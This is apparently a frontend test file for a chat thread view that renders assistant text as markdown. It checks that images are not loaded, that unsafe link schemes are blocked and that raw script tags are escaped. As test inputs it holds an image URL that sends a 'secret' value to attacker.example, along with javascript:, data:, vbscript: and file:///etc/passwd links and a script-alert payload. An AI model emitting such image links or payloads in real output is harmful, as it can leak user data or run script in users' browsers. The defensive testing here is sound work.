import { render, screen } from '@testing-library/react'
import { describe, expect, it, vi } from 'vitest'
import ThreadView from './ThreadView'

const show = (text: string) => render(<ThreadView entries={[{ key: 'a', kind: 'assistant', text }]} working={false} />)

describe('ThreadView markdown safety', () => {
  it('rendersAnImageAsTextWithNoImgElementAndNoRequest', () => {
    const fetchSpy = vi.spyOn(globalThis, 'fetch')
    const { container } = show('Look ![chart](https://attacker.example/?d=secret) and <img src="https://attacker.example/x">')

    expect(container.querySelector('img')).toBeNull()
    expect(screen.getByText(/\[image: chart \(https:\/\/attacker\.example\/\?d=secret\)\]/)).toBeInTheDocument()
    expect(fetchSpy).not.toHaveBeenCalled()
    fetchSpy.mockRestore()
  })

  it.each(['javascript:alert(1)', 'data:text/html;base64,AAAA', 'vbscript:x', 'file:///etc/passwd'])('doesNotMakeA%sLink', (href) => {
    const { container } = show(`[click me](${href})`)

    expect(container.querySelector('a')).toBeNull()
    expect(screen.getByText('click me')).toBeInTheDocument()
  })

  it('opensHttpsLinksInANewTabWithoutLeakingTheOpener', () => {
    show('[docs](https://example.com/a)')

    const link = screen.getByRole('link', { name: 'docs' })
    expect(link).toHaveAttribute('href', 'https://example.com/a')
    expect(link).toHaveAttribute('target', '_blank')
    expect(link).toHaveAttribute('rel', 'noopener noreferrer nofollow')
  })

  it('allowsMailtoAndKeepsRawHtmlEscaped', () => {
    const { container } = show('[mail](mailto:a@b.c) <script>alert(1)</script>')

    expect(screen.getByRole('link', { name: 'mail' })).toHaveAttribute('href', 'mailto:a@b.c')
    expect(container.querySelector('script')).toBeNull()
  })
})
